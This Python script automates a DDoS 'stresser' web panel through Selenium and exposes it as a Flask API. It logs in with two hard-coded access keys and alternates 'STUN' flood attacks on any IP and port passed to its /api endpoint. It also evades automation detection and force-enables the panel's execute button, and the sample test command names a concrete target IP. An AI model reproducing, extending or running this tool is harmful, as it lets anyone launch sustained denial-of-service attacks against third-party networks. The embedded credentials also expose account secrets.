from flask import Flask, request, jsonify
from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.common.keys import Keys
from webdriver_manager.chrome import ChromeDriverManager
import time
import threading
import queue
import sys
import random

app = Flask(__name__)
task_queue = queue.Queue()

# ------------------ CONFIGURATION ------------------
BASE_URL = "https://retrostress.net"
ACCESS_KEY_1 = "3a0b068d9f704dada8a68f099427d885cad23982e5e8452eb2c790d8d5c82d44"   # Account 1
ACCESS_KEY_2 = "66379198b6ac4f009f45adde553825a38397c5272cd94e6eb720549e531af899"   # Account 2 (replace!)

# Attack duration ranges (seconds)
RANGE_ACC1 = (1, 30)     # Account 1: 1-30 seconds
RANGE_ACC2 = (20, 50)    # Account 2: 20-50 seconds

# ------------------ ACCOUNT CLASS ------------------
class AccountSession:
    def __init__(self, name, access_key, duration_range):
        self.name = name
        self.access_key = access_key
        self.duration_range = duration_range
        self.driver = None
        self.wait = None
        self.last_activity = 0
        self.attack_in_progress = False
        self.keep_alive_running = True

    def setup_browser(self):
        chrome_options = Options()
        chrome_options.add_argument("--headless=new")
        chrome_options.add_argument("--no-sandbox")
        chrome_options.add_argument("--disable-dev-shm-usage")
        chrome_options.add_argument("--window-size=1920,1080")
        chrome_options.add_argument("--disable-blink-features=AutomationControlled")
        chrome_options.add_experimental_option("excludeSwitches", ["enable-automation"])
        chrome_options.add_argument("--disable-gpu")
        service = Service(ChromeDriverManager().install())
        return webdriver.Chrome(service=service, options=chrome_options)

    def init(self):
        print(f"[{self.name}] Initializing session...")
        self.driver = self.setup_browser()
        self.wait = WebDriverWait(self.driver, 30)
        try:
            self.driver.get(f"{BASE_URL}/auth")
            time.sleep(3)
            key_input = self.wait.until(EC.presence_of_element_located((By.ID, "accessKey")))
            key_input.send_keys(self.access_key)
            time.sleep(1)
            self.driver.find_element(By.ID, "loginSubmitBtn").click()
            time.sleep(8)
            self.driver.get(f"{BASE_URL}/panel")
            time.sleep(5)
            self.last_activity = time.time()
            print(f"[{self.name}] Panel ready")
            return True
        except Exception as e:
            print(f"[{self.name}] Init error: {e}")
            return False

    def ensure_alive(self):
        """Reload panel if unresponsive."""
        try:
            self.driver.find_element(By.CSS_SELECTOR, "input[placeholder='127.0.0.1']")
        except:
            print(f"[{self.name}] Panel unresponsive, reloading...")
            self.driver.get(f"{BASE_URL}/panel")
            time.sleep(3)
            self.last_activity = time.time()

    def refresh(self):
        """Force refresh the panel."""
        print(f"[{self.name}] Keep-alive: refreshing panel...")
        self.driver.get(f"{BASE_URL}/panel")
        time.sleep(2)
        self.last_activity = time.time()

    def keep_alive_worker(self):
        """Background thread: refreshes every 15 seconds if idle."""
        while self.keep_alive_running:
            time.sleep(10)
            if not self.attack_in_progress and (time.time() - self.last_activity) > 15:
                self.refresh()

    def clear_field(self, element):
        element.click()
        element.send_keys(Keys.CONTROL + "a")
        element.send_keys(Keys.BACKSPACE)

    def launch_attack(self, target_ip, target_port, duration):
        """Perform a single attack with given duration (seconds)."""
        self.attack_in_progress = True
        try:
            print(f"[{self.name}] Attacking {target_ip}:{target_port} for {duration}s")
            self.ensure_alive()
            self.driver.get(f"{BASE_URL}/panel")
            time.sleep(2)

            # Remove overlays
            self.driver.execute_script("document.querySelectorAll('.mud-overlay').forEach(el => el.remove());")

            # IP
            ip_input = self.driver.find_element(By.CSS_SELECTOR, "input[placeholder='127.0.0.1']")
            self.clear_field(ip_input)
            ip_input.send_keys(target_ip)

            # Port
            port_input = self.driver.find_element(By.CSS_SELECTOR, "input[type='number']")
            self.clear_field(port_input)
            port_input.send_keys(str(target_port))

            # Protocol ALL
            btns = self.driver.find_elements(By.XPATH, "//button[contains(text(), 'ALL')]")
            for btn in btns:
                if "ALL" in btn.text:
                    self.driver.execute_script("arguments[0].click();", btn)
                    break

            # Method STUN
            method_inputs = self.driver.find_elements(By.CSS_SELECTOR, ".method-autocomplete input")
            if method_inputs:
                self.clear_field(method_inputs[0])
                method_inputs[0].send_keys("STUN")
                time.sleep(0.5)
                method_inputs[0].send_keys(Keys.ENTER)

            # Duration
            duration_inputs = self.driver.find_elements(By.CSS_SELECTOR, "input[type='number']")
            if len(duration_inputs) > 1:
                self.clear_field(duration_inputs[1])
                duration_inputs[1].send_keys(str(duration))

            # Execute
            execute_btn = self.driver.find_element(By.CSS_SELECTOR, "button.panel-btn.accent")
            self.driver.execute_script("arguments[0].removeAttribute('disabled');", execute_btn)
            time.sleep(0.5)
            self.driver.execute_script("arguments[0].click();", execute_btn)

            self.last_activity = time.time()
            print(f"[{self.name}] Attack sent!")
            return True
        except Exception as e:
            print(f"[{self.name}] Attack error: {e}")
            return False
        finally:
            self.attack_in_progress = False

# ------------------ GLOBAL SESSIONS ------------------
acc1 = AccountSession("Account1", ACCESS_KEY_1, RANGE_ACC1)
acc2 = AccountSession("Account2", ACCESS_KEY_2, RANGE_ACC2)
sessions = [acc1, acc2]

# ------------------ WORKER (alternating attacks) ------------------
def worker():
    while True:
        task = task_queue.get()
        if task is None:
            break

        target_ip, target_port, total_time = task
        print("\n" + "="*60)
        print(f"NEW ATTACK TASK: {target_ip}:{target_port} for {total_time}s")
        print("2 accounts, alternating, no delay between attacks")
        print("="*60)

        start_time = time.time()
        elapsed = 0
        account_index = 0  # start with Account1

        while elapsed < total_time:
            current_account = sessions[account_index % 2]
            # Pick random duration within this account's range
            min_dur, max_dur = current_account.duration_range
            duration = random.randint(min_dur, max_dur)
            # Ensure we don't exceed remaining total time
            remaining = total_time - elapsed
            if duration > remaining:
                duration = remaining

            success = current_account.launch_attack(target_ip, target_port, duration)
            if success:
                # Wait for the attack to finish (no extra delay)
                time.sleep(duration)
                elapsed += duration
                print(f"[{current_account.name}] Attack finished. Total elapsed: {elapsed:.1f}/{total_time}s")
            else:
                # On failure, wait 2 seconds before retrying with same account?
                time.sleep(2)

            account_index += 1  # switch to other account

        print(f"\n[✓] Attack completed! Total time: {elapsed:.1f}s")

        task_queue.task_done()

# ------------------ FLASK ENDPOINTS ------------------
@app.route('/api', methods=['GET'])
def api_handler():
    ip = request.args.get('ip')
    port = request.args.get('port')
    requested_time = request.args.get('time')

    if not ip or not port or not requested_time:
        return jsonify({"status": "error", "message": "Missing ip/port/time"}), 400

    task_queue.put((ip, port, int(requested_time)))
    return jsonify({
        "status": "Attack Started (2 accounts, no delay)",
        "developer": "@Atinnn_00",
        "ip": ip,
        "port": port,
        "duration": int(requested_time),
        "queue_size": task_queue.qsize(),
        "account_ranges": {"Account1": "1-30s", "Account2": "20-50s"}
    })

@app.route('/health', methods=['GET'])
def health():
    return jsonify({
        "status": "healthy",
        "queue_size": task_queue.qsize(),
        "accounts": [
            {"name": acc1.name, "last_activity_sec": int(time.time() - acc1.last_activity) if acc1.last_activity else 0, "attack_in_progress": acc1.attack_in_progress},
            {"name": acc2.name, "last_activity_sec": int(time.time() - acc2.last_activity) if acc2.last_activity else 0, "attack_in_progress": acc2.attack_in_progress}
        ]
    })

# ------------------ MAIN ------------------
if __name__ == "__main__":
    print("="*60)
    print("RETROSTRESS API - TWO ACCOUNTS, NO DELAY, 24/7 KEEP ALIVE")
    print("="*60)

    # Initialise both accounts
    if not acc1.init():
        print("[-] Failed to initialise Account 1")
        sys.exit(1)
    if not acc2.init():
        print("[-] Failed to initialise Account 2")
        sys.exit(1)

    # Start keep-alive threads for both accounts
    threading.Thread(target=acc1.keep_alive_worker, daemon=True).start()
    threading.Thread(target=acc2.keep_alive_worker, daemon=True).start()

    # Start worker thread
    threading.Thread(target=worker, daemon=True).start()

    print("\n[+] API READY on port 5001")
    print("[+] Both panels refresh every 15 seconds when idle (session never expires)")
    print("[+] Attacks alternate between accounts with NO extra delay")
    print("\n📡 TEST:")
    print("   curl 'http://localhost:5001/api?ip=20.198.76.208&port=28828&time=180'")
    print("\n" + "="*60)

    app.run(host='0.0.0.0', port=5001, debug=False, threaded=True)